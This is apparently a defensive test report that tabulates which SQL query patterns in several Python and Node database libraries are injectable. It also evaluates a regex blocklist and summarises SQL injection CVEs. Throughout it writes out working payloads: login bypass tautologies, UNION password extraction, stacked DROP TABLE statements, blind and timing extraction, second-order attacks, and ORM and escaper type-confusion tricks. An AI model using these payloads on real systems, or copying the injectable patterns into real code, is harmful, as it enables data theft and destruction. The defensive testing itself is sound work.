# SQL injection tables

Measured on a Linux test machine, 8 October 2026: Debian 13, Python 3.13.5,
SQLite 3.46.1, PostgreSQL 17.11 (local, Unix socket), psycopg2 2.9.13,
psycopg 3.3.6, Django 5.2.7 and 5.2.8 (SQLite backend), SQLAlchemy 2.1.4,
PyMySQL 1.2.3, Node 20.19.2 with mysql 2.18.1, sqlstring 2.3.3, mysql2
3.24.5 and sql-escaper 1.5.2. No MySQL server was available: PyMySQL and
Node rows show the SQL text the client library generated, not MySQL's
response; one generated statement was executed on SQLite (row F1).
Payload `p` = `' OR 1=1 --` unless stated.

## Value slots and binding

| # | Code | Result |
|---|---|---|
| A1 | SQLite f-string login, `' OR '1'='1' --` | all 4 users returned |
| A2 | SQLite `?` bound, same payload | 0 rows |
| B1 | psycopg2 `%s` (client-side) | sent `name = ''' OR 1=1 --'`, 0 rows |
| B2 | psycopg2 quoted `'%s'` | sent `name = '''' OR 1=1 --''`, all rows |
| B5 | psycopg 3 quoted `'%s'` (server-side) | error: could not determine data type of parameter $1 |
| A6 | sqlite3 quoted `'?'` | error: Incorrect number of bindings |
| B9 | psycopg 3 `ClientCursor` quoted `'%s'` | same injectable text as psycopg2 |
| C4/C5 | Django `raw()` f-string / params | all rows / 0 rows |
| D1/D2 | SQLAlchemy `text()` f-string / `:p` | all rows / 0 rows |
| D7 | PyMySQL literal for `p` | `'\' OR 1=1 --'` |
| D9 | PyMySQL with `NO_BACKSLASH_ESCAPES` | `''' OR 1=1 --'` |
| D8 | PyMySQL quoted `'%s'` | `''\' OR 1=1 --''` (quote broken) |

## Structure slots

| # | Code | Result |
|---|---|---|
| A4 | SQLite `ORDER BY ?` with `name DESC` | insertion order, no sort, no error |
| B11 | PostgreSQL `ORDER BY %s` with `name desc` | insertion order, no error |
| B12 | PostgreSQL `SELECT %s::text` with `name` | literal `name` per row |
| A7 | SQLite `select "{col}"`, col closes the quote + UNION | all passwords |
| A7b | SQLite unquoted `select {col}` + UNION | all passwords |
| A7c | SQLite identifier with `"` doubled | payload stays one identifier |
| B10 | psycopg `sql.Identifier` with `"` + `; drop` | `"name"" from users; drop table audit; --"`, UndefinedColumn |
| F4 | mysql `escapeId` with backtick | `` `name`` FROM users; --` `` |
| F5 | mysql `??` in ORDER BY | `` ORDER BY `id`` desc, (select 1) -- ` `` (one identifier) |
| C3 | Django `order_by('username); select 1 --')` | FieldError |
| C3 | Django `order_by('password')` | accepted (sort by secret) |
| D3 | SQLAlchemy `order_by('password')` | accepted |
| D3 | SQLAlchemy `order_by('name desc; drop table users')` | CompileError: Can't resolve label reference |
| D4 | SQLAlchemy `order_by(text(user))`, `case when substr((select password ...),1,1)='p' ...` | ran; order flips with the secret's first character |
| D6 | SQLAlchemy `bindparam(expanding=True)` with `[1,2]` / `[]` | 2 rows / 0 rows |
| A5 | SQLite `LIKE ?` with `%` | 4 of 4 rows |
| A5c | SQLite `LIKE ?` with `_____` | every 5-letter name |
| A5b | escaped `\%` plus `ESCAPE '\'` | 0 rows |

## Type confusion in client-side escapers

| # | Library | Value in `password = ?` | Generated SQL |
|---|---|---|---|
| F1 | mysql 2.18.1 | `{password: 1}` | `` password = `password` = 1 `` |
| F1 | mysql 2.18.1 | `['a','b']` | `password = 'a', 'b'` |
| F1 | mysql 2.18.1 | `[['a','b']]` | `password = ('a', 'b')` |
| F1 | mysql 2.18.1 | `true` | `password = true` |
| F2 | mysql, `stringifyObjects: true` | `{password: 1}` | `password = '[object Object]'` |
| F3 | sqlstring 2.3.3, `stringifyObjects` false | `{password: 1}` | `` password = `password` = 1 `` |
| F3 | mysql2 3.24.5 / sql-escaper 1.5.2 | `{password: 1}` | `password = '[object Object]'` |
| F3 | sql-escaper 1.5.2 | `['a','b']` | `password = 'a', 'b'` |
| F3 | sql-escaper 1.5.2, `UPDATE users SET ?` | `{name:'x', role:'admin'}` | `` SET `name` = 'x', `role` = 'admin' `` |
| D7 | PyMySQL 1.2.3 | `['a','b']` / `{...}` / `True` | `('a','b')` / TypeError / `1` |

Row F1 executed on SQLite as
``SELECT name FROM users WHERE name = 'admin' AND password = `password` = 1``
returned `admin` without the password. Defaults checked: mysql 2.18.1
`multipleStatements` false; mysql2 3.24.5 source reads `options.multipleStatements || false`
(read, not executed).

## ORM pass-throughs (Django, SQLite backend)

| # | Code | 5.2.7 | 5.2.8 |
|---|---|---|---|
| C1 | `User.objects.filter(**{"username": "nobody", "email": "wrong@x", "_connector": "OR 1=1 OR"})` | both users; SQL `email = wrong@x OR 1=1 OR username = nobody` | TypeError: kwargs are invalid: '_connector' |
| C2 | same with keys allowlisted to username/email | 0 rows | 0 rows |
| C6 | `filter(username="admin", password__startswith="md5$")` | 1 row | not run |
| C6 | `password__startswith` = `md5$` + 22-char salt + `$` + first digest char | 1 row | not run |
| C6 | `password__startswith="xx"` | 0 rows | not run |

## Statements, second order, privileges, timing

| # | Setup | Result |
|---|---|---|
| A3 | sqlite3 `execute("select 1; drop table users")` | ProgrammingError: You can only execute one statement at a time |
| A3b | sqlite3 `executescript` same text | table dropped |
| B4 | psycopg2 concatenated `'x'; drop table audit; --` | table dropped |
| B7 | psycopg 3, parameters + second statement | cannot insert multiple commands into a prepared statement |
| B8 | psycopg 3, no parameters, `select 1; select 2` | allowed |
| A8 | user `admin'--` stored with binding, later string-built `UPDATE ... WHERE name = '{stored}' AND password = 'pw-evil'` | real admin's password changed; attacker row unchanged |
| B13 | role with `SELECT` on users only: injected `drop table audit` | must be owner of table audit |
| B13 | same role: injected `insert into audit` | permission denied for table audit |
| B13 | same role: injected `union select password from users` | both passwords returned |
| B14 | psycopg2 concatenated `... or (select 1 from pg_sleep(2)) is null` | +2.0 s |

## Blocklist from the reviewed GitHub skill

Regex list `INJECTION_PATTERNS` (quotes, `--`, `#`, `;`, `union.*select`,
`insert.*into`, `update.*set`, `delete.*from`, `drop.*table`, ...),
applied to lower-cased input:

| Input | Verdict |
|---|---|
| `O'Brien` | blocked |
| `Rock & Roll; live` | blocked |
| `Please update the settings page` | blocked |
| `delete my account from the list` | blocked |
| `1 or 1=1` | passed |
| `case when substr((select password from users where name=char(97,100,109,105,110)),1,1)=char(112) then name end` | passed |
| `name/**/union/**/select/**/password/**/from/**/users` | blocked |

## Field data

| Fact | Source |
|---|---|
| CWE-89 rank 3 in 2026 with 3,901 CVE records (rank 2 in 2025, 3 in 2024) | MITRE CWE Top 25 2026 |
| MOVEit CVE-2023-34362 exploited from 27 May 2023 by CL0P | CISA AA23-158A |
| 2,773 organizations affected by the MOVEit campaign | Emsisoft tally, 28 June 2024 |
| Django `_connector` SQL injection fixed in 5.2.8, 5.1.14, 4.2.26 | Django, 5 Nov 2025 |
| Django SQL injection in `range` and `in` lookups (CVE-2026-132092) fixed in 5.2.20, 6.0.11, 6.1.4 | Django, 2 Dec 2026 |
| mysql2 switched object formatting to sql-escaper after issue #4051 | node-mysql2, Feb 2026 |
| mysql2 up to 3.24.6: bound `?` values in `query()` injectable under `NO_BACKSLASH_ESCAPES` (CVE-2026-139877), fixed in 3.25.0 | GitHub advisory GHSA-f763-mv98-7rv9, Dec 2026 |
| PDO emulated prepares misparse `?` in identifiers and `\'` strings (PHP 8.4 better, 8.3 and earlier worse) | Assetnote, July 2025 |
